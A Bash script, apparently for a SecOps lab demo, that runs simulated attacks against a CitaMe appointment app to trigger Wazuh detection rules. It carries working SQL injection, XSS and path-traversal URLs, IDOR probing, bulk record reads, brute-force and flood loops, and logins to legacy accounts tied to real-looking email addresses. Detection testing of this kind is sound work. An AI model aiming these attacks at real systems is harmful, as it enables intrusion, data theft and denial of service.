#!/usr/bin/env bash
# =============================================================================
# Simulacion de ataques para la demostracion del laboratorio SecOps de CitaMe.
# Ejecutar DESDE LA LAPTOP (Git Bash en Windows, o cualquier terminal Linux/macOS),
# nunca contra un sistema que no sea el laboratorio propio.
#
#   bash scripts/simulate-attacks.sh <escenario>
#
# Escenarios y regla de Wazuh que deben disparar:
#   legacy     ingreso con cuentas iniciales del seeder original  -> 100112
#   idor       paciente intenta abrir citas ajenas                 -> 100120 / 100121
#   exfil      paciente abre 35 citas en menos de 2 minutos        -> 100131
#   web        URLs con inyeccion SQL y XSS                        -> 100180
#   suspicious 3 fallos y luego ingreso correcto                   -> 100109 / 100111
#   brute      12 contrasenas incorrectas                          -> 100110 + BLOQUEO 10 min
#   dos        350 peticiones en menos de 1 minuto                 -> 100181 + BLOQUEO 10 min
#
# "brute" y "dos" bloquean la IP de tu laptop durante 10 minutos (respuesta activa):
# dejalos para el final de la demo.
#
# Variables: TARGET (por defecto https://citame.lab), ATTACKER_EMAIL / ATTACKER_PASSWORD
# (cuenta paciente.atacante creada por DemoLabSeeder), VICTIM_IDS (ids de citas de la victima).
# =============================================================================
set -uo pipefail
TARGET="${TARGET:-https://citame.lab}"
JAR="$(mktemp)"
trap 'rm -f "$JAR"' EXIT
C=(curl -sk -o /dev/null -c "$JAR" -b "$JAR" -A "CitaMe-SecOps-Lab/1.0")

csrf() { curl -sk -c "$JAR" -b "$JAR" "$TARGET/login" | grep -o 'name="_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"$//'; }

login() { # login EMAIL PASSWORD -> imprime codigo HTTP y destino
  local token; token="$(csrf)"
  curl -sk -c "$JAR" -b "$JAR" -o /dev/null -w '%{http_code} -> %{redirect_url}\n' \
    --data-urlencode "_token=${token}" --data-urlencode "email=$1" --data-urlencode "password=$2" \
    "$TARGET/login"
}

need_attacker() {
  : "${ATTACKER_EMAIL:?Define ATTACKER_EMAIL (salida de DemoLabSeeder)}"
  : "${ATTACKER_PASSWORD:?Define ATTACKER_PASSWORD (salida de DemoLabSeeder)}"
  rm -f "$JAR"; login "$ATTACKER_EMAIL" "$ATTACKER_PASSWORD"
}

case "${1:-}" in
  legacy)
    for email in ulloadeifheltsteven@gmail.com deifhelt.ulloa@tecnacional.edu.ni; do
      echo -n "Probando cuenta inicial $email: "; login "$email" "$email"
    done ;;

  idor)
    need_attacker
    for id in ${VICTIM_IDS:-1 2 3 4 5 6}; do
      echo -n "GET /miscitas/$id -> "
      curl -sk -c "$JAR" -b "$JAR" -o /dev/null -w '%{http_code}\n' "$TARGET/miscitas/$id"
    done
    echo "Esperado: 403 en todas (antes de la correccion H1 devolvia 200)." ;;

  exfil)
    need_attacker
    ids=$(curl -sk -c "$JAR" -b "$JAR" "$TARGET/miscitas" | grep -o '/miscitas/[0-9]*/cancel' | grep -o '[0-9]*' | sort -un | head -35)
    [[ -n "$ids" ]] || ids=$(seq 11 45)
    n=0; for id in $ids; do "${C[@]}" "$TARGET/miscitas/$id"; n=$((n+1)); done
    echo "Se abrieron $n citas en pocos segundos." ;;

  web)
    for path in "/login?email=admin%27%20OR%201%3D1--" \
                "/miscitas?id=1%27%20UNION%20SELECT%20password%20FROM%20users--" \
                "/login?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E" \
                "/../../../../etc/passwd" ; do
      echo -n "GET $path -> "; curl -sk --path-as-is -o /dev/null -w '%{http_code}\n' "$TARGET$path"
    done ;;

  suspicious)
    : "${ATTACKER_EMAIL:?}" "${ATTACKER_PASSWORD:?}"
    for i in 1 2 3; do echo -n "Fallo $i: "; rm -f "$JAR"; login "$ATTACKER_EMAIL" "incorrecta-$i"; done
    echo -n "Ingreso correcto: "; rm -f "$JAR"; login "$ATTACKER_EMAIL" "$ATTACKER_PASSWORD" ;;

  brute)
    echo "AVISO: tu IP quedara bloqueada 10 minutos por la respuesta activa de Wazuh."
    for i in $(seq 1 12); do echo -n "Intento $i: "; rm -f "$JAR"; login "usuario$i@citame.lab" "Clave$i!"; done
    echo -n "Comprobando bloqueo (deberia fallar por tiempo de espera): "
    curl -sk -o /dev/null -m 5 -w '%{http_code}\n' "$TARGET/login" || echo "sin respuesta: IP bloqueada" ;;

  dos)
    echo "AVISO: tu IP quedara bloqueada 10 minutos."
    seq 1 350 | xargs -P 25 -I{} curl -sk -o /dev/null -m 5 "$TARGET/login?r={}"
    echo -n "Comprobando bloqueo: "; curl -sk -o /dev/null -m 5 -w '%{http_code}\n' "$TARGET/login" || echo "sin respuesta: IP bloqueada" ;;

  *)
    sed -n '2,25p' "$0"; exit 1 ;;
esac
